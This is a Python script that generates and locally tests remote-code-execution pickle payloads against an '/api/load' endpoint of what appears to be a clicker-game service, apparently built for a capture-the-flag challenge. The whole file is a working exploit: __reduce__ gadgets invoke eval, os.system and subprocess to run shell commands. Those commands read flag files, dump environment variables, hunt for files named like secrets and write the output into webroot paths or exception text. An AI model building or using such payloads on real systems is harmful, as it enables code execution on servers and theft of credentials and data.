#!/usr/bin/env python3
"""Build and locally validate RCE pickle gadget variants for /api/load."""
from __future__ import annotations

import base64
import argparse
import importlib.util
import json
import os
import pickle
import shlex
import sys
import time
from dataclasses import dataclass, asdict
from pathlib import Path

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT = HERE / "rce-gadget-output"
NONCE = "CDX04_GADGET_NONCE_20260705"
PICKLE_PROTOCOLS = (0, 2, 4, 5)
LOCAL_PROBE_FILES = [
    HERE / "codex04_rce_probe.txt",
    Path("/tmp/codex04_rce_probe.txt"),
]


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


class EvalString:
    def __init__(self, expr: str):
        self.expr = expr

    def __reduce__(self):
        return (eval, (self.expr,))


class TopLevelEval:
    def __init__(self, expr: str):
        self.expr = expr

    def __reduce__(self):
        return (eval, (self.expr,))


class SubprocessGetoutput:
    def __init__(self, command: str):
        self.command = command

    def __reduce__(self):
        import subprocess

        return (subprocess.getoutput, (self.command,))


class SubprocessCheckOutput:
    def __init__(self, command: str):
        self.command = command

    def __reduce__(self):
        import subprocess

        return (subprocess.check_output, (["/bin/sh", "-c", self.command],))


class OsSystem:
    def __init__(self, command: str):
        self.command = command

    def __reduce__(self):
        import os

        return (os.system, (self.command,))


@dataclass
class VariantResult:
    name: str
    pickle_file: str
    b64_file: str
    pickle_len: int
    local_type: str
    local_nonce_seen: bool
    local_preview: str
    note: str


def shell_expr(command: str) -> str:
    return f"__import__('os').popen({command!r}).read()"


def dict_expr(command: str, marker: str) -> str:
    return (
        "({'cucumbers': 42424242.4242, "
        "'totalHarvested': 42424242.4242, "
        "'totalClicks': 31337, "
        "'owned': {'codex04-marker': 1}, "
        "'badges': {}, 'consumables': {}, "
        "'redeemedCodes': {'CDX04_RCE': " + shell_expr(command) + "}, "
        "'achievements': {'codex04': True}, "
        "'fatigue': 0, 'lastFatigueUpdate': 0.0, 'lastClickAt': 0.0, "
        "'activeEvents': [], 'eventCooldowns': {}, 'nextEventRoll': 0.0, "
        f"'codex04Marker': {marker!r}}})"
    )


def write_expr(command: str, marker: str, filename: str) -> str:
    # Return a state dict while also writing the command output to a likely webroot-relative file.
    write_cmd = f"({command}) > {filename} 2>&1"
    return (
        "((lambda os: (os.system(" + repr(write_cmd) + "), "
        + dict_expr(f"cat {filename} 2>/dev/null; {command}", marker)
        + ")[1])(__import__('os')))"
    )


def multi_write_shell(command: str) -> str:
    paths = [
        "codex04_rce_probe.txt",
        "./codex04_rce_probe.txt",
        "/tmp/codex04_rce_probe.txt",
        "/app/codex04_rce_probe.txt",
        "/app/static/codex04_rce_probe.txt",
        "/srv/codex04_rce_probe.txt",
        "/var/www/html/codex04_rce_probe.txt",
    ]
    path_words = " ".join(shlex.quote(path) for path in paths)
    script = (
        "out=$({ " + command + "; } 2>&1); "
        "for p in " + path_words + "; do "
        "d=$(dirname \"$p\"); "
        "if [ -d \"$d\" ] && [ -w \"$d\" ]; then printf '%s\n' \"$out\" > \"$p\"; fi; "
        "done; "
        "printf '%s\n' \"$out\""
    )
    return script


def multi_write_expr(command: str, marker: str) -> str:
    script = multi_write_shell(command)
    return dict_expr(script, marker)


def typed_multi_write_expr(command: str, return_expr: str) -> str:
    # Execute command and file-exfiltrate output, but return a type-compatible value.
    script = multi_write_shell(command)
    return f"((lambda os: (os.system({script!r}), {return_expr})[1])(__import__('os')))"


def raise_output_expr(command: str) -> str:
    return f"(_ for _ in ()).throw(Exception({shell_expr(command)}))"


def raise_multi_write_expr(command: str) -> str:
    return f"(_ for _ in ()).throw(Exception({shell_expr(multi_write_shell(command))}))"


def make_variants(oracle, remote: bool):
    sample = oracle.SAMPLES[5]
    base_state = oracle.state_like_from_sample(sample, "CDX04_RCE_VARIANT_BASE")
    if remote:
        cmd = (
            f"echo BEGIN_{NONCE}; "
            "echo DIRECT_FLAG_PATHS; "
            "cat /flag /flag.txt /flag* /app/flag /app/flag.txt /app/flag* /data/flag /data/flag.txt /data/flag* /home/*/flag /home/*/flag.txt /home/*/flag* 2>/dev/null; "
            "echo ENVIRONMENT; env 2>/dev/null | sort | sed -n '1,120p'; "
            "echo FLAG_FIND; "
            "find / /app /data /home /tmp -maxdepth 4 -type f \\( -iname '*flag*' -o -iname '*secret*' \\) -print 2>/dev/null "
            "| sed -n '1,120p' "
            "| while IFS= read -r f; do echo ---$f; head -c 2000 \"$f\" 2>/dev/null; echo; done; "
            "echo WHOAMI; id 2>/dev/null; pwd 2>/dev/null; "
            "echo LISTINGS; ls -la / /app /data /home . 2>/dev/null; "
            f"echo END_{NONCE}"
        )
    else:
        cmd = f"printf 'BEGIN_{NONCE}\\nLOCAL_SELF_TEST\\nEND_{NONCE}\\n'"

    variants = {}

    def add_protocol_variants(name: str, obj, note: str) -> None:
        for proto in PICKLE_PROTOCOLS:
            variants[f"p{proto}_{name}"] = (
                pickle.dumps(obj, protocol=proto),
                f"{note}; pickle protocol {proto}",
            )

    def add_noeval_profile(prefix: str, command: str, note: str) -> None:
        redeemed = dict(base_state)
        redeemed["redeemedCodes"] = dict(redeemed.get("redeemedCodes", {}))
        redeemed["redeemedCodes"][f"CDX04_{prefix.upper()}_SUBPROCESS"] = SubprocessGetoutput(command)
        add_protocol_variants(
            f"noeval_{prefix}_subprocess_getoutput_state",
            redeemed,
            f"{note}; canonical state with subprocess.getoutput output in redeemedCodes",
        )

        add_protocol_variants(
            f"noeval_{prefix}_top_level_subprocess_getoutput",
            SubprocessGetoutput(command),
            f"{note}; top-level subprocess.getoutput returns command output string",
        )

        add_protocol_variants(
            f"noeval_{prefix}_top_level_subprocess_check_output",
            SubprocessCheckOutput(command),
            f"{note}; top-level subprocess.check_output returns command output bytes",
        )

        add_protocol_variants(
            f"noeval_{prefix}_top_level_os_system_multi_write",
            OsSystem(multi_write_shell(command)),
            f"{note}; top-level os.system writes command output to likely paths",
        )

        numeric = dict(base_state)
        numeric["cucumbers"] = OsSystem(multi_write_shell(command))
        numeric["totalHarvested"] = 42424242.4242
        add_protocol_variants(
            f"noeval_{prefix}_canonical_numeric_os_system_multi_write_state",
            numeric,
            f"{note}; canonical numeric state executes os.system multi-write and returns an int",
        )

    nested = dict(base_state)
    nested["codex04CommandOutput"] = EvalString(shell_expr(cmd))
    nested.setdefault("redeemedCodes", {})["CDX04_RCE"] = EvalString(shell_expr(cmd))
    add_protocol_variants(
        "nested_eval_string_state",
        nested,
        "dict-shaped state with command output as nested strings",
    )

    canonical_redeemed = dict(base_state)
    canonical_redeemed["redeemedCodes"] = dict(canonical_redeemed.get("redeemedCodes", {}))
    canonical_redeemed["redeemedCodes"]["CDX04_RCE"] = EvalString(shell_expr(cmd))
    add_protocol_variants(
        "canonical_redeemed_exec_state",
        canonical_redeemed,
        "canonical top-level state; command output lands in redeemedCodes",
    )

    canonical_numeric = dict(base_state)
    canonical_numeric["cucumbers"] = EvalString(typed_multi_write_expr(cmd, "42424242.4242"))
    canonical_numeric["totalHarvested"] = 42424242.4242
    add_protocol_variants(
        "canonical_numeric_multi_write_state",
        canonical_numeric,
        "canonical top-level state; numeric field executes and returns a float while file-exfiltrating output",
    )

    add_protocol_variants(
        "top_level_eval_dict",
        TopLevelEval(dict_expr(cmd, "CDX04_TOPLEVEL_EVAL")),
        "top-level eval returns the entire state dict",
    )

    add_protocol_variants(
        "top_level_eval_write_webroot",
        TopLevelEval(write_expr(cmd, "CDX04_WRITE_WEBROOT", "codex04_rce_probe.txt")),
        "top-level eval writes codex04_rce_probe.txt then returns state dict",
    )

    add_protocol_variants(
        "top_level_eval_write_tmp",
        TopLevelEval(write_expr(cmd, "CDX04_WRITE_TMP", "/tmp/codex04_rce_probe.txt")),
        "top-level eval writes /tmp/codex04_rce_probe.txt then returns state dict",
    )

    add_protocol_variants(
        "top_level_eval_multi_write",
        TopLevelEval(multi_write_expr(cmd, "CDX04_MULTI_WRITE")),
        "top-level eval writes command output to multiple likely paths then returns state dict",
    )

    add_protocol_variants(
        "top_level_eval_raise_output",
        TopLevelEval(raise_output_expr(cmd)),
        "top-level eval raises an exception whose message is command output",
    )

    add_protocol_variants(
        "top_level_eval_raise_multi_write",
        TopLevelEval(raise_multi_write_expr(cmd)),
        "top-level eval writes command output to likely paths, then raises it as exception text",
    )

    if remote:
        direct_cmd = (
            f"echo BEGIN_{NONCE}; "
            "echo DIRECT_FLAG_PATHS; "
            "cat /flag /flag.txt /flag* /app/flag /app/flag.txt /app/flag* /data/flag /data/flag.txt /data/flag* /home/*/flag /home/*/flag.txt /home/*/flag* 2>/dev/null; "
            "echo WHOAMI; id 2>/dev/null; pwd 2>/dev/null; "
            f"echo END_{NONCE}"
        )
    else:
        direct_cmd = cmd

    add_protocol_variants(
        "direct_top_level_eval_raise_output",
        TopLevelEval(raise_output_expr(direct_cmd)),
        "direct-path command profile; raises command output as exception text",
    )

    add_protocol_variants(
        "direct_top_level_eval_raise_multi_write",
        TopLevelEval(raise_multi_write_expr(direct_cmd)),
        "direct-path command profile; writes output to likely paths, then raises it as exception text",
    )

    add_protocol_variants(
        "direct_top_level_eval_multi_write",
        TopLevelEval(multi_write_expr(direct_cmd, "CDX04_DIRECT_MULTI_WRITE")),
        "direct-path command profile; writes output to multiple likely paths then returns state dict",
    )

    add_protocol_variants(
        "direct_top_level_eval_dict",
        TopLevelEval(dict_expr(direct_cmd, "CDX04_DIRECT_TOPLEVEL_EVAL")),
        "direct-path command profile; returns the entire state dict",
    )
    add_noeval_profile("direct", direct_cmd, "direct-path command profile without builtins.eval")

    if remote:
        flagonly_cmd = (
            f"printf 'BEGIN_{NONCE}\\n'; "
            "cat /flag /flag.txt /flag* /app/flag /app/flag.txt /app/flag* /data/flag /data/flag.txt /data/flag* /home/*/flag /home/*/flag.txt /home/*/flag* 2>/dev/null; "
            f"printf '\\nEND_{NONCE}\\n'"
        )
    else:
        flagonly_cmd = cmd

    add_protocol_variants(
        "flagonly_top_level_eval_raise_output",
        TopLevelEval(raise_output_expr(flagonly_cmd)),
        "flag-only command profile; raises compact flag output as exception text",
    )

    add_protocol_variants(
        "flagonly_top_level_eval_raise_multi_write",
        TopLevelEval(raise_multi_write_expr(flagonly_cmd)),
        "flag-only command profile; writes compact output to likely paths, then raises it as exception text",
    )

    add_protocol_variants(
        "flagonly_top_level_eval_multi_write",
        TopLevelEval(multi_write_expr(flagonly_cmd, "CDX04_FLAGONLY_MULTI_WRITE")),
        "flag-only command profile; writes compact output to multiple likely paths then returns state dict",
    )

    add_protocol_variants(
        "flagonly_top_level_eval_dict",
        TopLevelEval(dict_expr(flagonly_cmd, "CDX04_FLAGONLY_TOPLEVEL_EVAL")),
        "flag-only command profile; returns the entire state dict",
    )
    add_noeval_profile("flagonly", flagonly_cmd, "flag-only command profile without builtins.eval")

    return variants


def preview(obj) -> str:
    try:
        return json.dumps(obj, ensure_ascii=False, sort_keys=True, default=str)[:1000]
    except Exception:
        return repr(obj)[:1000]


def cleanup_local_probe_files() -> None:
    for path in LOCAL_PROBE_FILES:
        try:
            path.unlink()
        except FileNotFoundError:
            pass
        except OSError:
            pass


def local_probe_file_preview() -> str:
    chunks = []
    for path in LOCAL_PROBE_FILES:
        try:
            text = path.read_text(encoding="utf-8", errors="replace")
        except OSError:
            continue
        chunks.append(f"{path}: {text[:1000]}")
    return "\n".join(chunks)


def main() -> int:
    global NONCE
    parser = argparse.ArgumentParser()
    parser.add_argument("--nonce", default=NONCE)
    args = parser.parse_args()
    NONCE = args.nonce

    oracle = load_oracle()
    run_dir = OUT / time.strftime("%Y%m%d-%H%M%S")
    run_dir.mkdir(parents=True, exist_ok=True)
    results: list[VariantResult] = []

    for mode, remote in [("local_selftest", False), ("remote_flag", True)]:
        mode_dir = run_dir / mode
        mode_dir.mkdir()
        for name, (payload, note) in make_variants(oracle, remote).items():
            pkl = mode_dir / f"{name}.pickle"
            b64 = mode_dir / f"{name}.b64.txt"
            pkl.write_bytes(payload)
            b64.write_bytes(base64.b64encode(payload))
            local_obj = None
            local_nonce_seen = False
            local_type = "not-executed"
            local_preview = ""
            if not remote:
                cleanup_local_probe_files()
                old_cwd = Path.cwd()
                os.chdir(HERE)
                try:
                    try:
                        local_obj = pickle.loads(payload)
                    except Exception as exc:
                        local_obj = f"{type(exc).__name__}: {exc}"
                        local_type = "exception:" + type(exc).__name__
                finally:
                    os.chdir(old_cwd)
                if not local_type.startswith("exception:"):
                    local_type = type(local_obj).__name__
                file_preview = local_probe_file_preview()
                local_preview = preview(local_obj)
                if file_preview:
                    local_preview += "\n" + file_preview
                local_nonce_seen = NONCE in local_preview
            results.append(
                VariantResult(
                    name=f"{mode}/{name}",
                    pickle_file=str(pkl.relative_to(HERE)),
                    b64_file=str(b64.relative_to(HERE)),
                    pickle_len=len(payload),
                    local_type=local_type,
                    local_nonce_seen=local_nonce_seen,
                    local_preview=local_preview,
                    note=note,
                )
            )

    summary = {"nonce": NONCE, "results": [asdict(r) for r in results]}
    (run_dir / "summary.json").write_text(json.dumps(summary, ensure_ascii=False, indent=2), encoding="utf-8")
    lines = ["# rce_gadget_variant_lab", "", f"nonce: `{NONCE}`", ""]
    for r in results:
        lines.append(
            f"- `{r.name}` len={r.pickle_len} local_type={r.local_type} "
            f"nonce_seen={r.local_nonce_seen} pickle=`{r.pickle_file}` note={r.note}"
        )
    (run_dir / "summary.md").write_text("\n".join(lines) + "\n", encoding="utf-8")
    print("\n".join(lines))
    ok = all(r.local_nonce_seen for r in results if r.name.startswith("local_selftest/"))
    return 0 if ok else 1


if __name__ == "__main__":
    raise SystemExit(main())
